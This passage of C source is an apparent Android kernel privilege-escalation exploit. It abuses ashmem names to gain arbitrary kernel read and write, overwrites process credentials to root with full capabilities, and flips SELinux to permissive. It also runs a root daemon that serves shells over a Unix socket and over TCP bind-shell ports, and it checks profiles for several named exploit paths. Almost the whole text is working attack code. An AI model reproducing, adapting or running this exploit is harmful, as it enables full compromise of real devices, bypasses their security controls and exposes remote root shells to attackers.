    return !status && getuid() == 0 && geteuid() == 0;
}

static int root_shell_client(void) {
    int fd = root_connect();
    if (fd < 0)
        return 1;
    int status = gl_shell_request(fd);
    close(fd);
    return status < 0 ? 1 : status;
}

static int root_command(int count, char **words) {
    int fd = root_connect();
    if (fd < 0)
        return 1;
    int status = gl_shell_command(fd, count, words);
    close(fd);
    return status < 0 ? 1 : status;
}

static int root_su(int argc, char **argv) {
    int i = 1;
    while (i < argc) {
        const char *word = argv[i];
        if (!strcmp(word, "-c") || !strcmp(word, "--command")) {
            i++;
            break;
        }
        if (word[0] == '-') {
            i++;
            continue;
        }
        i++;
        break;
    }
    int interactive = i >= argc;

    char comm[20], saved[20] = {0};
    prctl(PR_GET_NAME, saved, 0, 0, 0);
    gl_shell_unique_comm(comm, sizeof(comm));
    prctl(PR_SET_NAME, comm, 0, 0, 0);
    int patched = root_su_patch(comm);
    prctl(PR_SET_NAME, saved, 0, 0, 0);
    if (patched) {
        if (interactive)
            gl_shell_exec_shell();
        else
            gl_shell_exec_command(argc - i, argv + i);
        return 127;
    }

    if (interactive)
        return root_shell_client();
    return root_command(argc - i, argv + i);
}

static int root_menu(void) {
    const char *menu = gl_shell_write_menu();
    if (!menu) {
        bad("cannot write the menu script, errno %d", errno);
        return 1;
    }
    if (getuid() == 0 && geteuid() == 0) {
        gl_shell_exec_menu();
        return 127;
    }
    if (!root_daemon_present())
        return -1;
    char comm[20], saved[20] = {0};
    prctl(PR_GET_NAME, saved, 0, 0, 0);
    gl_shell_unique_comm(comm, sizeof(comm));
    prctl(PR_SET_NAME, comm, 0, 0, 0);
    int patched = root_su_patch(comm);
    prctl(PR_SET_NAME, saved, 0, 0, 0);
    if (patched) {
        gl_shell_exec_menu();
        return 127;
    }
    bad("cannot reach root to open the menu, %s", strerror(errno));
    return 1;
}

static int root_client(int argc, char **argv) {
    int fd = root_connect();
    if (fd < 0)
        return 1;
    for (int i = 2; i < argc; i++) {
        if (i != 2)
            write(fd, " ", 1);
        write(fd, argv[i], strlen(argv[i]));
    }
    write(fd, "\n", 1);
    shutdown(fd, SHUT_WR);
    char buf[4096];
    ssize_t n;
    while ((n = read(fd, buf, sizeof(buf))) > 0)
        write(1, buf, (size_t)n);
    close(fd);
    return 0;
}

static int prepare_root_listener(void) {
    int s = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    memcpy(sa.sun_path + 1, ROOT_SOCK_NAME, sizeof(ROOT_SOCK_NAME) - 1);
    socklen_t salen =
        (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + sizeof(ROOT_SOCK_NAME) - 1);
    if (s < 0 || bind(s, (struct sockaddr *)&sa, salen) < 0 || listen(s, 4) < 0) {
        bad("command socket setup failed, errno %d", errno);
        if (s >= 0)
            close(s);
        return 0;
    }
    root_listener = s;
    bind_listener = gl_shell_bind_listener(GL_BIND_SHELL_PORT);
    lm_listener = gl_shell_bind_listener(GL_LM_SHELL_PORT);
    if (bind_listener < 0)
        bad("cannot bind port %d, errno %d", GL_BIND_SHELL_PORT, errno);
    if (lm_listener < 0)
        bad("cannot bind port %d, errno %d", GL_LM_SHELL_PORT, errno);
    return 1;
}

static void close_root_listeners(void) {
    if (root_listener >= 0)
        close(root_listener);
    if (bind_listener >= 0)
        close(bind_listener);
    if (lm_listener >= 0)
        close(lm_listener);
}

static void root_server(void) {
    int s = root_listener;
    if (s < 0)
        _exit(111);
    for (;;) {
        while (waitpid(-1, NULL, WNOHANG) > 0)
            ;
        struct pollfd waiting[3];
        waiting[0].fd = s;
        waiting[1].fd = bind_listener;
        waiting[2].fd = lm_listener;
        for (unsigned i = 0; i < 3; i++) {
            waiting[i].events = POLLIN;
            waiting[i].revents = 0;
        }
        if (poll(waiting, 3, -1) <= 0)
            continue;
        for (unsigned i = 1; i < 3; i++) {
            if (!(waiting[i].revents & POLLIN))
                continue;
            int cs = accept(waiting[i].fd, NULL, NULL);
            if (cs < 0)
                continue;
            int raw = waiting[i].fd == lm_listener;
            pid_t session = fork();
            if (session == 0) {
                close_root_listeners();
                gl_shell_serve_socket(cs, raw);
                _exit(0);
            }
            close(cs);
        }
        if (!(waiting[0].revents & POLLIN))
            continue;
        int c = accept(s, NULL, NULL);
        if (c < 0)
            continue;
        char cmd[4096];
        int passed[3];
        unsigned passed_count = 0;
        long n = gl_shell_read_request(c, cmd, sizeof(cmd), passed, &passed_count);
        if (n <= 0) {
            for (unsigned i = 0; i < passed_count; i++)
                close(passed[i]);
            close(c);
            continue;
        }
        if (cmd[0] == GL_PATCH_REQUEST) {
            unsigned char reply = patch_client_credentials(c, cmd + 1) ? 0 : 1;
            write(c, &reply, 1);
            for (unsigned i = 0; i < passed_count; i++)
                close(passed[i]);
            close(c);
            continue;
        }
        if (cmd[0] == GL_SHELL_REQUEST) {
            pid_t session = fork();
            if (session == 0) {
                close_root_listeners();
                _exit(gl_shell_serve(c, passed, passed_count) < 0 ? 1 : 0);
            }
            for (unsigned i = 0; i < passed_count; i++)
                close(passed[i]);
            close(c);
            continue;
        }
        if (cmd[0] == GL_COMMAND_REQUEST) {
            pid_t session = fork();
            if (session == 0) {
                close_root_listeners();
                _exit(gl_shell_serve_command(c, cmd + 1, passed, passed_count) < 0 ? 1 : 0);
            }
            for (unsigned i = 0; i < passed_count; i++)
                close(passed[i]);
            close(c);
            continue;
        }
        for (unsigned i = 0; i < passed_count; i++)
            close(passed[i]);
        pid_t p = fork();
        if (p == 0) {
            dup2(c, 0);
            dup2(c, 1);
            dup2(c, 2);
            close_root_listeners();
            close(c);
            execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
            _exit(127);
        }
        close(c);
        waitpid(p, NULL, 0);
    }
}

#include "gl_reclaim.h"

#if GL_KERNEL64
#include "gl_ion.h"
#define GL_ION_AVAILABLE 1
#else
#define GL_ION_AVAILABLE 0
#endif

static void blob_word(uint8_t *blob, unsigned object_off, gl_word value) {
    memcpy(blob + object_off - ASHMEM_NAME_PREFIX_LEN, &value, sizeof(value));
}

static int set_name_no_zeros(int fd, const uint8_t *blob, size_t len) {
    char name[ASHMEM_NAME_LEN];
    memset(name, 'A', sizeof(name));
    for (size_t i = 0; i < len; i++)
        name[i] = blob[i] ? (char)blob[i] : 1;
    name[len] = 0;
    return ioctl(fd, ASHMEM_SET_NAME, name);
}

static int set_name_zero_at(int fd, const uint8_t *blob, size_t pos) {
    char name[ASHMEM_NAME_LEN];
    memset(name, 'A', sizeof(name));
    for (size_t i = 0; i < pos; i++)
        name[i] = blob[i] ? (char)blob[i] : 1;
    name[pos] = 0;
    return ioctl(fd, ASHMEM_SET_NAME, name);
}

static int set_ashmem_blob(int fd, const uint8_t *blob, size_t len) {
    if (set_name_no_zeros(fd, blob, len)) {
        bad("ashmem_set_name failed at %zu bytes, errno %d", len, errno);
        return -1;
    }
    for (size_t i = len; i > 0; i--)
        if (!blob[i - 1] && set_name_zero_at(fd, blob, i - 1)) {
            bad("ashmem_set_name failed at zero %zu, errno %d", i - 1, errno);
            return -1;
        }
    return 0;
}

static void forge_unlocked_mutex(uint8_t *blob) {
    memset(blob + CFB_MUTEX - ASHMEM_NAME_PREFIX_LEN, 0, CFB_MUTEX_SIZE);
    blob_word(blob, CFB_MUTEX, 1);
}

static gl_word g_krw_pos;

static ssize_t kernel_zero_once(int fd, gl_word target, const void *data, size_t len) {
    uint8_t blob[96];
    memset(blob, 0x41, sizeof(blob));
    forge_unlocked_mutex(blob);
    blob_word(blob, CFB_PAGE, target - 1);
    if (set_ashmem_blob(fd, blob, sizeof(blob)))
        return -1;

    long page_size = sysconf(_SC_PAGESIZE);
    if (page_size <= 0 || len + 1 >= (size_t)page_size) {
        errno = EINVAL;
        return -1;
    }
    uint8_t *fault =
        mmap(NULL, (size_t)page_size * 2, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (fault == MAP_FAILED ||
        mprotect(fault + page_size, (size_t)page_size, PROT_READ | PROT_WRITE)) {
        if (fault != MAP_FAILED)
            munmap(fault, (size_t)page_size * 2);
        return -1;
    }
    uint8_t *src = fault + page_size - 1;
    memcpy(src + 1, data, len);
    errno = 0;
    ssize_t ret = write(fd, src, len + 1);
    int saved_errno = errno;
    munmap(fault, (size_t)page_size * 2);
    if (ret < 0 && saved_errno == EFAULT)
        return (ssize_t)len;
    errno = saved_errno;
    return ret;
}

static ssize_t kernel_read_once(int fd, gl_word target, void *data, size_t len) {
    uint8_t blob[96];
    memset(blob, 0x41, sizeof(blob));
    forge_unlocked_mutex(blob);
    blob_word(blob, CFB_PAGE, target - g_krw_pos);
    blob_word(blob, CFB_NEEDS_READ_FILL, 0);
    blob[CFB_READ_IN_PROGRESS - ASHMEM_NAME_PREFIX_LEN] = 0;
    blob[CFB_WRITE_IN_PROGRESS - ASHMEM_NAME_PREFIX_LEN] = 0;
    if (set_ashmem_blob(fd, blob, sizeof(blob)))
        return -1;
    errno = 0;
    ssize_t ret = read(fd, data, len);
    if (ret > 0)
        g_krw_pos += (gl_word)ret;
    return ret;
}

static void store_le32(uint8_t *buffer, size_t off, uint32_t value) {
    memcpy(buffer + off, &value, sizeof(value));
}

static ssize_t kernel_write_data(int fd, gl_word target, const void *data, size_t len,
                                 size_t window) {
    uint8_t snapshot[KRW_WINDOW_MAX], outgoing[KRW_WINDOW_MAX], verify[KRW_WINDOW_MAX];

    if (!len || window > sizeof(snapshot) || len + 2u > window || (target & 3u)) {
        errno = EINVAL;
        return -1;
    }
    if (kernel_read_once(fd, target, snapshot, window) != (ssize_t)window) {
        bad("write 0x%llx failed, could not snapshot %zu bytes", GL_A(target), window);
        return -1;
    }

    size_t span = (len + 3u) & ~(size_t)3u;
    for (; span + 2u <= window; span += 4)
        if (!snapshot[span] && !snapshot[span + 1])
            break;
    if (span + 2u > window) {
        bad("write 0x%llx refused, no zero guard within %zu bytes", GL_A(target), window);
        errno = ENOSPC;
        return -1;
    }
    memcpy(outgoing, snapshot, span);
    memcpy(outgoing, data, len);

    long page_size = sysconf(_SC_PAGESIZE);
    if (page_size <= 0 || span >= (size_t)page_size) {
        errno = EINVAL;
        return -1;
    }
    uint8_t *guard =
        mmap(NULL, (size_t)page_size * 2, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (guard == MAP_FAILED)
        return -1;
    if (mprotect(guard, (size_t)page_size, PROT_READ | PROT_WRITE)) {
        munmap(guard, (size_t)page_size * 2);
        return -1;
    }
    uint8_t *src = guard + page_size - span;
    memcpy(src, outgoing, span);

    uint8_t blob[96];
    memset(blob, 0x41, sizeof(blob));
    forge_unlocked_mutex(blob);
    blob_word(blob, CFB_PAGE, target);
    if (set_ashmem_blob(fd, blob, sizeof(blob))) {
        munmap(guard, (size_t)page_size * 2);
        return -1;
    }

    errno = 0;
    ssize_t ret = write(fd, src, span + 1);
    int saved_errno = errno;
    munmap(guard, (size_t)page_size * 2);
    if (ret >= 0 || saved_errno != EFAULT) {
        bad("write 0x%llx returned %zd errno %d, wanted efault", GL_A(target), ret, saved_errno);
        errno = saved_errno;
        return -1;
    }

    if (kernel_read_once(fd, target, verify, window) != (ssize_t)window)
        return -1;
    if (memcmp(verify, data, len) || memcmp(verify + len, outgoing + len, span - len) ||
        verify[span] || verify[span + 1] ||
        memcmp(verify + span + 2, snapshot + span + 2, window - span - 2)) {
        bad("write 0x%llx does not read back, the target may be partly written", GL_A(target));
        errno = EIO;
        return -1;
    }
    return (ssize_t)len;
}

static int kernel_zero_credential_ids(int fd, gl_word cred) {
    uint8_t zeros[CRED_IDS_LEN] = {0};
    return kernel_zero_once(fd, cred + CRED_UID_OFF + 1, zeros, sizeof(zeros)) ==
           (ssize_t)sizeof(zeros);
}

static int kernel_read_u32(int fd, gl_word target, uint32_t *value) {
    return kernel_read_once(fd, target, value, sizeof(*value)) == sizeof(*value);
}

static int kernel_read_word(int fd, gl_word target, gl_word *value) {
    return kernel_read_once(fd, target, value, sizeof(*value)) == sizeof(*value);
}

static int kernel_ptr(gl_word p) {
    return (uint64_t)p >= GL_KPTR_LOW && (uint64_t)p < GL_KPTR_HIGH && !(p & 3u);
}

static int heap_ptr(gl_word p) {
    gl_word high = g_dmap_mode ? 0xffffffff00000000ull : GL_HEAP_HIGH;
    return (uint64_t)p >= GL_HEAP_LOW && (uint64_t)p < high && !(p & (GL_WORD - 1u));
}

#if GL_KERNEL64
static void repair_fake_fops(int fd) {
    static const unsigned slots[] = {FOPS_COMPAT_IOCTL, FOPS_LLSEEK};
    for (unsigned i = 0; i < sizeof(slots) / sizeof(slots[0]); i++) {
        gl_word real = 0;
        if (!kernel_read_word(fd, ASHMEM_FOPS + slots[i], &real) || !kernel_ptr(real)) {
            bad("cannot read the real fops slot 0x%x", slots[i]);
            continue;
        }
        if (kernel_write_data(fd, g_fake_fops + slots[i], &real, sizeof(real), FOPS_WINDOW) ==
            (ssize_t)sizeof(real))
            info("fops slot 0x%x restored to 0x%llx", slots[i], GL_A(real));
        else
            bad("cannot restore fops slot 0x%x, 32 bit ashmem stays broken", slots[i]);
    }
}
#endif

static int validate_runtime_profile(int fd) {
    char comm[17] = {0};
    gl_word next = 0, previous = 0;
    if (kernel_read_once(fd, INIT_TASK + TASK_COMM_OFF, comm, 16) != 16 ||
        strncmp(comm, "swapper", 7)) {
        bad("profile anchor failed, init task comm is %s", comm);
        return 0;
    }
    if (!kernel_read_word(fd, INIT_TASK_TASKS, &next) ||
        !kernel_read_word(fd, INIT_TASK_TASKS + GL_WORD, &previous) || !kernel_ptr(next) ||
        !kernel_ptr(previous)) {
        bad("profile anchor failed, task list next 0x%llx previous 0x%llx", GL_A(next),
            GL_A(previous));
        return 0;
    }
    return 1;
}

static gl_word find_task_by_comm(int fd, const char *want, unsigned *matches) {
    gl_word found = 0, link = 0;
    *matches = 0;
    if (!kernel_read_word(fd, INIT_TASK_TASKS + GL_WORD, &link))
        return 0;

    for (unsigned count = 0; count < 4096; count++) {
        if (link == INIT_TASK_TASKS)
            break;
        if (!heap_ptr(link))
            break;
        gl_word task = link - TASK_TASKS_OFF;
        if (!heap_ptr(task))
            break;
        char comm[17] = {0};
        if (kernel_read_once(fd, task + TASK_COMM_OFF, comm, 16) != 16)
            break;
        if (!strncmp(comm, want, 16)) {
            if (!found)
                found = task;
            (*matches)++;
        }
        gl_word prev = 0;
        if (!kernel_read_word(fd, link + GL_WORD, &prev) || prev == link)
            break;
        link = prev;
    }
    return found;
}

static gl_word find_current_task(int fd) {
    char self_comm[17] = {0};
    unsigned matches = 0;
    prctl(PR_GET_NAME, self_comm, 0, 0, 0);
    return find_task_by_comm(fd, self_comm, &matches);
}

static gl_word find_task_by_pid(int fd, pid_t want) {
    gl_word link = 0;
    if (!kernel_read_word(fd, INIT_TASK_TASKS + GL_WORD, &link))
        return 0;
    for (unsigned count = 0; count < 4096; count++) {
        if (link == INIT_TASK_TASKS || !heap_ptr(link))
            break;
        gl_word task = link - TASK_TASKS_OFF;
        if (!heap_ptr(task))
            break;
        uint32_t pid = 0;
        if (!kernel_read_u32(fd, task + TASK_PID_OFF, &pid))
            break;
        if (pid == (uint32_t)want)
            return task;
        gl_word prev = 0;
        if (!kernel_read_word(fd, link + GL_WORD, &prev) || prev == link)
            break;
        link = prev;
    }
    return 0;
}

#define CRED_IDENTITY_WORDS (CRED_IDENTITY_LEN / 4u)
#define CRED_CAPS_WORD ((CRED_CAPS_OFF - CRED_UID_OFF) / 4u)

static int read_credential_identity(int fd, gl_word cred, uint32_t *identity) {
    return kernel_read_once(fd, cred + CRED_UID_OFF, identity, CRED_IDENTITY_LEN) ==
           (ssize_t)CRED_IDENTITY_LEN;
}

static int credential_layout_ok(const uint32_t *identity, uint32_t uid, uint32_t gid) {
    if (identity[0] != uid || identity[1] != gid || identity[4] != uid || identity[5] != gid)
        return 0;
    const uint32_t *caps = identity + CRED_CAPS_WORD;
    for (unsigned set = 0; set < CRED_CAP_SETS; set++)
        if (caps[set * 2 + 1] & ~CAP_FULL_HI)
            return 0;
    return 1;
}

static int install_root_credentials(int fd, gl_word cred) {
    uint8_t identity[CRED_IDENTITY_LEN];
    memset(identity, 0, sizeof(identity));
    for (unsigned set = 0; set < CRED_CAP_SETS; set++) {
        size_t off = CRED_CAPS_OFF - CRED_UID_OFF + set * 8u;
        store_le32(identity, off, CAP_FULL_LO);
        store_le32(identity, off + 4u, CAP_FULL_HI);
    }
    return kernel_write_data(fd, cred + CRED_UID_OFF, identity, sizeof(identity), CRED_WINDOW) ==
           (ssize_t)sizeof(identity);
}

static int set_selinux_permissive(int fd) {
    if (!kernel_ptr(SELINUX_ENFORCING)) {
        bad("profile has no selinux_enforcing address, selinux stays enforcing");
        return 0;
    }
    uint32_t before = 0xffffffffu;
    if (!kernel_read_u32(fd, SELINUX_ENFORCING, &before) || before > 1u) {
        bad("selinux_enforcing 0x%llx reads 0x%08x, not a flag", GL_A(SELINUX_ENFORCING), before);
        return 0;
    }
    if (before == 0) {
        good("selinux already permissive");
        return 1;
    }
    uint32_t permissive = 0;
    info("write 0 to 0x%llx", GL_A(SELINUX_ENFORCING));
    if (kernel_write_data(fd, SELINUX_ENFORCING, &permissive, sizeof(permissive),
                          SELINUX_WINDOW) != (ssize_t)sizeof(permissive)) {
        uint8_t zeros[3] = {0};
        if (kernel_zero_once(fd, SELINUX_ENFORCING + 1, zeros, sizeof(zeros)) !=
            (ssize_t)sizeof(zeros)) {
            bad("selinux write failed, it stays enforcing");
            return 0;
        }
    }
    uint32_t after = 0xffffffffu;
    kernel_read_u32(fd, SELINUX_ENFORCING, &after);
    if (after == 0)
        good("selinux permissive");
    else
        bad("selinux still enforcing");
    return after == 0;
}

static int restore_selinux_enforcing(int fd) {
    if (!kernel_ptr(SELINUX_ENFORCING)) {
        bad("profile has no selinux_enforcing address; cannot restore enforcing");
        return 0;
    }
    uint32_t before = 0xffffffffu;
    if (!kernel_read_u32(fd, SELINUX_ENFORCING, &before) || before > 1u) {
        bad("selinux_enforcing 0x%llx reads 0x%08x, not a flag", GL_A(SELINUX_ENFORCING), before);
        return 0;
    }
    if (before == 1) {
        good("selinux already enforcing");
        return 1;
    }
    uint32_t enforcing = 1;
    info("restore selinux_enforcing=1 at 0x%llx", GL_A(SELINUX_ENFORCING));
    if (kernel_write_data(fd, SELINUX_ENFORCING, &enforcing, sizeof(enforcing),
                          SELINUX_WINDOW) != (ssize_t)sizeof(enforcing)) {
        bad("cannot restore selinux_enforcing, staying permissive");
        return 0;
    }
    uint32_t after = 0xffffffffu;
    kernel_read_u32(fd, SELINUX_ENFORCING, &after);
    if (after == 1) {
        good("selinux enforcing restored");
        return 1;
    }
    bad("selinux_enforcing readback 0x%08x, staying permissive", after);
    return 0;
}

static int pin_init_cred_usage(int fd) {
    if (!kernel_ptr(INIT_CRED)) {
        bad("profile has no valid init_cred address");
        return 0;
    }
    uint32_t usage = 0;
    if (!kernel_read_u32(fd, INIT_CRED, &usage)) {
        bad("cannot read init_cred usage at 0x%llx", GL_A(INIT_CRED));
        return 0;
    }
    if (usage >= 0x40000000u) {
        good("init_cred usage already pinned 0x%08x", usage);
        return 1;
    }
    uint32_t pinned = 0x40000000u;
    if (kernel_write_data(fd, INIT_CRED, &pinned, sizeof(pinned), 0x20) !=
        (ssize_t)sizeof(pinned)) {
        bad("cannot pin init_cred usage at 0x%llx", GL_A(INIT_CRED));
        return 0;
    }
    uint32_t after = 0;
    if (!kernel_read_u32(fd, INIT_CRED, &after) || after < 0x40000000u) {
        bad("init_cred usage readback 0x%08x", after);
        return 0;
    }
    good("init_cred usage pinned 0x%08x -> 0x%08x", usage, after);
    return 1;
}

static int swap_task_to_init_cred(int fd, gl_word task) {
    if (!kernel_ptr(INIT_CRED))
        return 0;
    gl_word creds[2] = {INIT_CRED, INIT_CRED};
    if (kernel_write_data(fd, task + TASK_REAL_CRED_OFF, creds, sizeof(creds),
                          CRED_WINDOW) != (ssize_t)sizeof(creds))
        return 0;
    gl_word verify[2] = {0, 0};
    if (kernel_read_once(fd, task + TASK_REAL_CRED_OFF, verify, sizeof(verify)) !=
            (ssize_t)sizeof(verify) ||
        verify[0] != INIT_CRED || verify[1] != INIT_CRED) {
        bad("init_cred swap readback 0x%llx/0x%llx", GL_A(verify[0]), GL_A(verify[1]));
        return 0;
    }
    return 1;
}

static int patch_task_credentials(int fd, gl_word task, uint32_t uid, uint32_t gid) {
    gl_word real_cred = 0, cred = 0;
    if (!kernel_read_word(fd, task + TASK_REAL_CRED_OFF, &real_cred) ||
        !kernel_read_word(fd, task + TASK_CRED_OFF, &cred) || !kernel_ptr(real_cred) ||
        !kernel_ptr(cred))
        return 0;
    uint32_t identity[CRED_IDENTITY_WORDS] = {0};
    int identity_readable = read_credential_identity(fd, cred, identity);

    int full = 0;
    if (!identity_readable)
        bad("credentials unreadable at 0x%llx, zeroing the ids only", GL_A(cred));
    else if (!credential_layout_ok(identity, uid, gid))
        bad("credentials at 0x%llx do not match this task, zeroing the ids only", GL_A(cred));
    else
        full = install_root_credentials(fd, cred);

    if (!full && !kernel_zero_credential_ids(fd, cred))
        return 0;

    uint32_t ids[CRED_IDS_LEN / 4];
    if (kernel_read_once(fd, cred + CRED_UID_OFF, ids, sizeof(ids)) != (ssize_t)sizeof(ids))
        return 0;
    for (unsigned i = 0; i < sizeof(ids) / sizeof(ids[0]); i++)
        if (ids[i] != 0)
            return 0;

    if (full) {
        if (real_cred != cred && !install_root_credentials(fd, real_cred))
            bad("real_cred 0x%llx not patched, current_cred() is still root", GL_A(real_cred));
        good("uid 0 with all capabilities");
    } else {
        good("uid 0 without capabilities");
    }
    return 1;
}

static int patch_client_credentials(int client_fd, const char *comm) {
    struct ucred peer;
    socklen_t peer_len = sizeof(peer);
    if (g_krw_fd < 0 || !comm || !*comm)
        return 0;
    if (getsockopt(client_fd, SOL_SOCKET, SO_PEERCRED, &peer, &peer_len) ||
        peer_len != sizeof(peer) || peer.pid <= 0)
        return 0;

    char path[64], actual[32] = {0};
    snprintf(path, sizeof(path), "/proc/%d/comm", (int)peer.pid);
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    ssize_t got = read(fd, actual, sizeof(actual) - 1);
    close(fd);
    if (got <= 0)
        return 0;
    while (got && (actual[got - 1] == '\n' || actual[got - 1] == '\r'))
        actual[--got] = 0;
    if (strncmp(actual, comm, 16))
        return 0;

    unsigned matches = 0;
    gl_word task = find_task_by_comm(g_krw_fd, actual, &matches);
    if (!task || matches != 1)
        return 0;
    return patch_task_credentials(g_krw_fd, task, peer.uid, peer.gid);
}

static int validate_ldisc_profile(char *error, size_t error_size) {
    if (GL_WORD != 4u) {
        snprintf(error, error_size, "tty-ldisc-callgadget-v1 is an arm32 path");
        return 0;
    }
    if (g_profile.exploit.kaslr) {
        snprintf(error, error_size, "tty-ldisc-callgadget-v1 requires exploit.kaslr=0");
        return 0;
    }
    const gl_word pointers[] = {
        (gl_word)g_profile.addr.init_task,           (gl_word)g_profile.addr.selinux_enforcing,
        (gl_word)g_profile.addr.tty_ldiscs,          (gl_word)g_profile.addr.ldisc_call_gadget,
        (gl_word)g_profile.addr.prepare_kernel_cred, (gl_word)g_profile.addr.commit_creds,
        (gl_word)g_profile.addr.write_scratch,       (gl_word)g_profile.addr.lock_anchor_base,
        (gl_word)g_profile.addr.zero_word_gadget,
    };
    for (unsigned i = 0; i < sizeof(pointers) / sizeof(pointers[0]); i++)
        if (!kernel_ptr(pointers[i])) {
            snprintf(error, error_size, "ldisc profile has invalid kernel address %llx",
                     GL_A(pointers[i]));
            return 0;
        }
    if (!g_profile.layout.waiter_size || g_profile.layout.waiter_size > 0x80u ||
        !g_profile.layout.mcast_copy_size || g_profile.layout.mcast_copy_size > 512u ||
        (uint64_t)g_profile.layout.mcast_waiter_off + g_profile.layout.waiter_size >
            g_profile.layout.mcast_copy_size) {
        snprintf(error, error_size, "ldisc profile has bad stamp geometry");
        return 0;
    }
    if (!g_profile.layout.lock_anchor_stride || (g_profile.layout.lock_anchor_stride & 3u) ||
        g_profile.layout.lock_anchor_bytes < g_profile.layout.lock_anchor_stride) {
        snprintf(error, error_size, "ldisc profile has bad lock anchor region");
        return 0;
    }
    if (!g_profile.layout.mm_obj_size || (g_profile.layout.mm_obj_size & 0x3fu) || !MM_OBJS ||
        (uint64_t)g_profile.layout.mm_obj_size * MM_OBJS > MM_SLAB_SIZE) {
        snprintf(error, error_size, "ldisc profile has bad mm_struct geometry");
        return 0;
    }
    const uint32_t offsets[] = {
        g_profile.layout.ldisc_num_off,   g_profile.layout.ldisc_ioctl_off, g_profile.layout.task_prio_off,
        g_profile.layout.task_flags_off,  g_profile.layout.task_pi_blocked_off,
    };
    for (unsigned i = 0; i < sizeof(offsets) / sizeof(offsets[0]); i++)
        if (offsets[i] & 3u) {
            snprintf(error, error_size, "ldisc profile has a misaligned offset %08x", offsets[i]);
            return 0;
        }
    if (RECLAIM_FOPS_OFF + g_profile.layout.ldisc_ioctl_off + GL_WORD > RECLAIM_TASK_OFF ||
        RECLAIM_TASK_OFF + g_profile.layout.task_pi_blocked_off + 4u > MM_SLAB_SIZE) {
        snprintf(error, error_size, "ldisc profile offsets do not fit the reclaim page");
        return 0;
    }
    long cpus = sysconf(_SC_NPROCESSORS_CONF);
    if (cpus <= 0 || WAITER_CORE >= (uint32_t)cpus || CONSUMER_CORE >= (uint32_t)cpus ||
        WAITER_CORE == CONSUMER_CORE || CONSUMER_DELAY_US < 1000u ||
        CONSUMER_DELAY_US > 1000000u) {
        snprintf(error, error_size, "ldisc profile has invalid CPU or timing parameters");
        return 0;
    }
    return 1;
}

static int validate_loaded_profile(char *error, size_t error_size) {
    if (!strcmp(g_profile.exploit.path, "tty-ldisc-callgadget-v1"))
        return validate_ldisc_profile(error, error_size);
    if (!strcmp(g_profile.exploit.path, "ion-phys-v1")) {
        if (!GL_ION_AVAILABLE) {
            snprintf(error, error_size, "ion-phys-v1 requires the arm64-kernel build");
            return 0;
        }
        if (g_profile.exploit.kaslr) {
            snprintf(error, error_size, "ion-phys-v1 requires exploit.kaslr=0");
            return 0;
        }
    } else if (strcmp(g_profile.exploit.path, "configfs-mm-reclaim-v1")) {
        snprintf(error, error_size, "unsupported exploit path: %s", g_profile.exploit.path);
        return 0;
    }
    const gl_word addresses[] = {
        INIT_TASK,          PI_TASK,       ASHMEM_FOPS,       ASHMEM_MISC_FOPS,
        ASHMEM_OPEN,        ASHMEM_RELEASE, ASHMEM_IOCTL,      ASHMEM_MMAP,
        CONFIGFS_READ_FILE, CONFIGFS_WRITE_FILE,
    };
    for (unsigned i = 0; i < sizeof(addresses) / sizeof(addresses[0]); i++)
        if (!kernel_ptr(addresses[i])) {
            snprintf(error, error_size, "profile contains invalid kernel address %llx",
                     GL_A(addresses[i]));
            return 0;
        }
    const uint32_t offsets[] = {
        TASK_TASKS_OFF,  TASK_REAL_CRED_OFF, TASK_CRED_OFF,  TASK_COMM_OFF,
        TASK_PID_OFF,    TSK_PRIO_SEED,      TSK_PI_ZERO_LO, TSK_PI_ZERO_HI, TSK_PI_ANCHOR,
    };
    for (unsigned i = 0; i < sizeof(offsets) / sizeof(offsets[0]); i++)
        if (offsets[i] >= 0x2000u || (offsets[i] & 3u)) {
            snprintf(error, error_size, "profile contains invalid structure offset %08x",
                     offsets[i]);
            return 0;
        }
    long processor_count = sysconf(_SC_NPROCESSORS_CONF);
    if (processor_count <= 0 || WAITER_CORE >= (uint32_t)processor_count ||
        CONSUMER_CORE >= (uint32_t)processor_count || WAITER_CORE >= CPU_SETSIZE ||
        CONSUMER_CORE >= CPU_SETSIZE ||
        WAITER_CORE == CONSUMER_CORE || CONSUMER_DELAY_US < 1000u ||
        CONSUMER_DELAY_US > 1000000u) {
        snprintf(error, error_size, "profile contains invalid CPU or timing parameters");
        return 0;
    }
    const unsigned fake_task_room = MM_SLAB_SIZE - RECLAIM_TASK_OFF;
    if (PROFILE_THUMB > 1u || (PROFILE_THUMB && GL_WORD != 4u) || !TSK_PRIO_SEED ||
        TSK_PRIO_SEED + TSK_PRIO_SEED_WORDS * 4u > fake_task_room ||
        TSK_PI_ZERO_HI < TSK_PI_ZERO_LO || TSK_PI_ZERO_HI > fake_task_room ||
        (TSK_PI_ANCHOR && (TSK_PI_ANCHOR < TSK_PI_ZERO_LO ||
                           TSK_PI_ANCHOR + GL_WORD > TSK_PI_ZERO_HI))) {
        snprintf(error, error_size, "profile contains inconsistent task offsets");
        return 0;
    }
    if (TASK_REAL_CRED_OFF + GL_WORD != TASK_CRED_OFF ||
        TASK_CRED_OFF + GL_WORD != TASK_COMM_OFF ||
        !kernel_ptr(g_profile.addr.kernel_image_base) || !g_profile.analysis.kernel_size ||
        g_profile.analysis.kernel_similarity_ppm > 1000000u) {
        snprintf(error, error_size, "profile contains inconsistent layout metadata");
        return 0;
    }
    const gl_word image_addresses[] = {
        ASHMEM_FOPS,       ASHMEM_OPEN,          ASHMEM_RELEASE, ASHMEM_IOCTL,
        ASHMEM_MMAP,       CONFIGFS_READ_FILE,   CONFIGFS_WRITE_FILE,
    };
    for (unsigned i = 0; i < sizeof(image_addresses) / sizeof(image_addresses[0]); i++)
        if (image_addresses[i] < g_profile.addr.kernel_image_base ||
            image_addresses[i] - g_profile.addr.kernel_image_base >= g_profile.analysis.kernel_size) {
            snprintf(error, error_size, "profile address %llx is outside its kernel image",
                     GL_A(image_addresses[i]));
            return 0;
        }
    if (SELINUX_ENFORCING != 0 &&
        (!kernel_ptr(SELINUX_ENFORCING) ||
         SELINUX_ENFORCING - g_profile.addr.kernel_image_base < g_profile.analysis.kernel_size)) {
